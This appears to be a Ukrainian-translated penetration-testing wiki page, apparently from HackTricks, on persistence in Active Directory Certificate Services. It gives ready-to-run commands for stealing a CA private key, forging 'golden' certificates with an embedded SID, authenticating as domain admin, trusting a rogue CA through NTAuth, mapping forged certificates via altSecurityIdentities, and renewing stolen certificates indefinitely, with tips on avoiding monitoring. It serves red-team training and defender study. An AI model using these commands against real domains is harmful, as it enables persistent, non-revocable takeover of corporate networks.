# <span class="translation-source-anchor" id="ad-cs-domain-persistence"></span>Закріплення в домені AD CS

{{#include ../../../banners/hacktricks-training.md}}

**Це короткий огляд методів закріплення в домені, описаних у [https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)**. Докладніше див. тут.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="forging-certificates-with-stolen-ca-certificates-golden-certificate---dpersist1"></span>Підроблення сертифікатів за допомогою викрадених сертифікатів CA (золотий сертифікат) — DPERSIST1

Як визначити, чи є сертифікат сертифікатом CA?

Визначити, що сертифікат є сертифікатом CA, можна за наявності кількох умов:<sup>[[5]](#references)</sup>

- Сертифікат зберігається на сервері CA, а його закритий ключ захищено DPAPI комп’ютера або апаратними засобами, як-от TPM/HSM, якщо операційна система їх підтримує.
- Поля Issuer і Subject сертифіката збігаються з розрізненим іменем CA.
- Розширення «CA Version» присутнє виключно в сертифікатах CA.
- У сертифікаті відсутні поля Extended Key Usage (EKU).

Щоб видобути закритий ключ цього сертифіката, підтримуваним способом є використання засобу `certsrv.msc` на сервері CA через вбудований графічний інтерфейс. Однак цей сертифікат нічим не відрізняється від інших сертифікатів, що зберігаються в системі, тому для його видобування можна застосувати такі методи, як [техніка THEFT2](certificate-theft.md#user-certificate-theft-via-dpapi-theft2).

Сертифікат і закритий ключ також можна отримати за допомогою Certipy, виконавши таку команду:<sup>[[2]](#references)</sup>

```bash
certipy ca 'corp.local/administrator@ca.corp.local' -hashes :123123.. -backup
```

Отримавши сертифікат CA і його закритий ключ у форматі `.pfx`, можна скористатися такими інструментами, як [ForgeCert](https://github.com/GhostPack/ForgeCert), щоб створити дійсні сертифікати:

```bash
# Generating a new certificate with ForgeCert
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword Password123! --Subject "CN=User" --SubjectAltName localadmin@theshire.local --NewCertPath localadmin.pfx --NewCertPassword Password123!

# Generating a new certificate with certipy
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=CORP,DC=LOCAL'

# Authenticating using the new certificate with Rubeus
Rubeus.exe asktgt /user:localdomain /certificate:C:\ForgeCert\localadmin.pfx /password:Password123!

# Authenticating using the new certificate with certipy
certipy auth -pfx administrator_forged.pfx -dc-ip 172.16.126.128
```

> [!WARNING]
> Щоб процес пройшов успішно, користувач, для якого підробляють сертифікат, має бути активним і мати змогу автентифікуватися в Active Directory. Підробляти сертифікат для спеціальних облікових записів, як-от krbtgt, неефективно.

Цей підроблений сертифікат буде **дійсним** до зазначеної кінцевої дати та **доти, доки буде дійсним кореневий сертифікат CA** (зазвичай від 5 до **понад 10 років**). Він також дійсний для **комп’ютерів**, тож у поєднанні із **S4U2Self** зловмисник може **зберігати закріплення на будь-якому комп’ютері домену** , доки сертифікат CA залишається дійсним.\
Крім того, **сертифікати, створені** цим методом, **неможливо відкликати** , оскільки CA про них не знає.

### <span class="translation-source-anchor" id="operating-under-strong-certificate-mapping-enforcement-2025"></span>Робота в умовах суворого примусового застосування зіставлення сертифікатів (2025 р. і пізніше)

Починаючи з 11 лютого 2025 року (після розгортання KB5014754), контролери домену за замовчуванням використовують для зіставлення сертифікатів режим **повного примусового застосування** . На практиці це означає, що ваші підроблені сертифікати мають:

- Містити надійний зв’язок із цільовим обліковим записом (наприклад, розширення безпеки SID), або
- Поєднуватися з надійним явним зіставленням в атрибуті `altSecurityIdentities` цільового об’єкта.<sup>[[1]](#references)</sup>

Надійний спосіб закріпитися — створити підроблений сертифікат, пов’язаний ланцюжком із викраденим корпоративним CA, а потім додати надійне явне зіставлення до суб’єкта-жертви:

```powershell
# Example: map a forged cert to a target account using Issuer+Serial (strong mapping)
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'           # reverse DN format expected by AD
$SerialR = '1200000000AC11000000002B'                  # serial in reversed byte order
$Map     = "X509:<I>$Issuer<SR>$SerialR"             # strong mapping format
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Примітки
- Якщо ви можете створювати підроблені сертифікати з розширенням безпеки SID, вони зіставлятимуться неявно навіть у режимі повного примусового застосування. В іншому разі віддавайте перевагу надійним явним зіставленням. Докладніше про явні зіставлення див. у розділі [закріплення облікового запису](account-persistence.md).
- Відкликання тут не допомагає захисникам: підроблені сертифікати невідомі базі даних CA, а тому їх неможливо відкликати.

#### <span class="translation-source-anchor" id="full-enforcement-compatible-forging-sid-aware"></span>Підроблення, сумісне з режимом Full Enforcement (з урахуванням SID)

Оновлені інструменти дають змогу вбудувати SID безпосередньо, завдяки чому золоті сертифікати залишаються придатними до використання навіть тоді, коли DC відхиляють слабкі зіставлення:<sup>[[3]](#references)</sup>

```bash
# Certify 2.0 integrates ForgeCert and can embed SID
Certify.exe forge --ca-pfx CORP-DC-CA.pfx --ca-pass Password123! \
  --upn administrator@corp.local --sid S-1-5-21-1111111111-2222222222-3333333333-500 \
  --outfile administrator_sid.pfx

# Certipy also supports SID in forged certs
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local \
  -sid S-1-5-21-1111111111-2222222222-3333333333-500 -out administrator_sid.pfx
```

Вбудувавши SID, ви уникаєте потреби змінювати `altSecurityIdentities`, за яким можуть стежити, і водночас проходите перевірки надійних зіставлень.

## <span class="translation-source-anchor" id="trusting-rogue-ca-certificates---dpersist2"></span>Додавання довіри до сертифікатів шахрайського CA — DPERSIST2

Об’єкт `NTAuthCertificates` призначений для зберігання одного або кількох **сертифікатів CA** у своєму атрибуті `cacertificate`, який використовує Active Directory (AD). Процес перевірки **контролером домену** передбачає перевірку об’єкта `NTAuthCertificates` на наявність запису, що відповідає **зазначеному ЦС** у полі Issuer сертифіката, що проходить автентифікацію **сертифіката**. Якщо відповідність знайдено, автентифікація продовжується.<sup>[[5]](#references)</sup>

Зловмисник може додати самопідписаний сертифікат CA до об’єкта `NTAuthCertificates`, якщо має контроль над цим об’єктом AD. Зазвичай право змінювати цей об’єкт мають лише учасники групи **Enterprise Admin** , а також груп **Domain Admins** або **Administrators** у **домені кореня лісу**. Вони можуть змінити об’єкт `NTAuthCertificates` за допомогою `certutil.exe` командою `certutil.exe -dspublish -f C:\Temp\CERT.crt NTAuthCA`, або скористатися [**засобом PKI Health Tool**](https://docs.microsoft.com/en-us/troubleshoot/windows-server/windows-security/import-third-party-ca-to-enterprise-ntauth-store#method-1---import-a-certificate-by-using-the-pki-health-tool).

Інші корисні команди для цього методу:

```bash
# Add/remove and inspect the Enterprise NTAuth store
certutil -enterprise -f -AddStore NTAuth C:\Temp\CERT.crt
certutil -enterprise -viewstore NTAuth
certutil -enterprise -delstore NTAuth <Thumbprint>

# (Optional) publish into AD CA containers to improve chain building across the forest
certutil -dspublish -f C:\Temp\CERT.crt RootCA          # CN=Certification Authorities
certutil -dspublish -f C:\Temp\CERT.crt CA               # CN=AIA
```

Ця можливість особливо актуальна в поєднанні з раніше описаним методом, який використовує ForgeCert для динамічного створення сертифікатів.

> Особливості зіставлення після 2025 року: додавання шахрайського CA до NTAuth лише встановлює довіру до CA, що видав сертифікат. Щоб використовувати кінцеві сертифікати для входу, коли DC працюють у режимі **Full Enforcement**, кінцевий сертифікат має містити розширення безпеки SID або на цільовому об’єкті має бути налаштовано надійне явне зіставлення (наприклад, Issuer+Serial у `altSecurityIdentities`). Див. {{#ref}}account-persistence.md{{#endref}}.

## <span class="translation-source-anchor" id="malicious-misconfiguration---dpersist3"></span>Шкідливе неправильне налаштування — DPERSIST3

Можливостей для **закріплення** завдяки **зміні дескрипторів безпеки компонентів AD CS** чимало. Зловмисник із підвищеними правами може використати зміни, описані в розділі «[Підвищення привілеїв у домені](domain-escalation.md)», зі шкідливою метою. Це охоплює надання «прав керування» (наприклад, WriteOwner/WriteDACL тощо) для чутливих компонентів:<sup>[[5]](#references)</sup>

- **Об’єкт комп’ютера AD сервера CA**
- **Сервер RPC/DCOM сервера CA**
- Будь-який **дочірній об’єкт або контейнер AD** у **`CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`** (наприклад, контейнер Certificate Templates, контейнер Certification Authorities, об’єкт NTAuthCertificates тощо)
- **Групи AD, яким організація явно делегувала права керування CA або шаблонами** . Вбудована група Cert Publishers має право публікувати сертифікати в об’єктах користувачів в AD; саме членство в групі не надає прав керування CA чи шаблонами або прав на реєстрацію. Окремо перевірте відповідні дозволи CA та шаблонів. Див. [опис групи Cert Publishers від Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers) і [дозволи для шаблонів сертифікатів](https://learn.microsoft.com/en-us/intune/configmgr/protect/plan-design/planning-for-certificate-template-permissions).

Приклад зловмисної реалізації: зловмисник, який має в домені **підвищені дозволи** , додає дозвіл **`WriteOwner`** до стандартного шаблону сертифіката **`User`** , призначаючи себе суб’єктом цього дозволу. Щоб скористатися цим, зловмисник спочатку змінює власника шаблону **`User`** на себе. Після цього для шаблону задають значення **`mspki-certificate-name-flag`** **1** , щоб увімкнути **`ENROLLEE_SUPPLIES_SUBJECT`** і дозволити користувачеві вказати альтернативне ім’я суб’єкта в запиті. Потім зловмисник може **зареєструватися** за допомогою **шаблону**, указавши ім’я **адміністратора домену** як альтернативне ім’я, і використати отриманий сертифікат для автентифікації як DA.

Практичні параметри, які зловмисники можуть налаштувати для довготривалого збереження присутності в домені (повний опис і способи виявлення див. у {{#ref}}domain-escalation.md{{#endref}}):

- Прапорці політики CA, які дозволяють отримувати SAN від запитувачів (наприклад, увімкнення `EDITF_ATTRIBUTESUBJECTALTNAME2`). Це дає змогу використовувати шляхи атаки на кшталт ESC1.
- DACL шаблону або його параметри, що дозволяють видавати сертифікати, придатні для автентифікації (наприклад, додавання EKU Client Authentication і ввімкнення `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`).
- Керування об’єктом `NTAuthCertificates` або контейнерами CA, щоб постійно повторно додавати шахрайські центри сертифікації, якщо захисники спробують їх видалити.

> [!TIP]
> У захищених середовищах після KB5014754 поєднання цих помилок конфігурації з явними надійними зіставленнями (`altSecurityIdentities`) гарантує, що видані або підроблені сертифікати залишатимуться придатними до використання навіть тоді, коли контролери домену примусово застосовують надійне зіставлення.

### <span class="translation-source-anchor" id="certificate-renewal-abuse-esc14-for-persistence"></span>Зловживання поновленням сертифікатів (ESC14) для збереження присутності

Якщо ви скомпрометували сертифікат, придатний для автентифікації (або сертифікат агента реєстрації), ви можете **поновлювати його безстроково** , доки шаблон, що його видає, залишається опублікованим, а ваш центр сертифікації довіряє ланцюжку видавця. Поновлення зберігає початкові прив’язки до ідентичності, але подовжує строк дії, через що витіснити зловмисника складно, якщо не виправити шаблон або не перевидати CA.<sup>[[4]](#references)</sup>

```bash
# Renew a stolen user cert to extend validity
certipy req -ca CORP-DC-CA -template User -pfx stolen_user.pfx -renew -out user_renewed_2026.pfx

# Renew an on-behalf-of cert issued via an Enrollment Agent
certipy req -ca CORP-DC-CA -on-behalf-of 'CORP/victim' -pfx agent.pfx -renew -out victim_renewed.pfx
```

Якщо контролери домену працюють у режимі **повного застосування**, додайте `-sid <victim SID>` (або використовуйте шаблон, який іще містить розширення безпеки SID), щоб поновлений кінцевий сертифікат і далі надійно зіставлявся без змін у `altSecurityIdentities`. Зловмисники з правами адміністратора CA також можуть змінити `policy\RenewalValidityPeriodUnits`, щоб подовжити строк дії поновлених сертифікатів, перш ніж видати собі сертифікат.<sup>[[2]](#references)[[4]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft KB5014754 — зміни автентифікації на основі сертифікатів на контролерах домену Windows (графік застосування та надійні зіставлення)](https://support.microsoft.com/en-au/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [Certipy — довідник команд і використання forge/auth](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [3] [SpecterOps — Certify 2.0 (інтегрований forge з підтримкою SID)](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [Огляд зловживання поновленням ESC14](https://www.adcs-security.com/attacks/esc14)
- [5] [SpecterOps — Certified Pre-Owned: зловживання службами сертифікатів Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
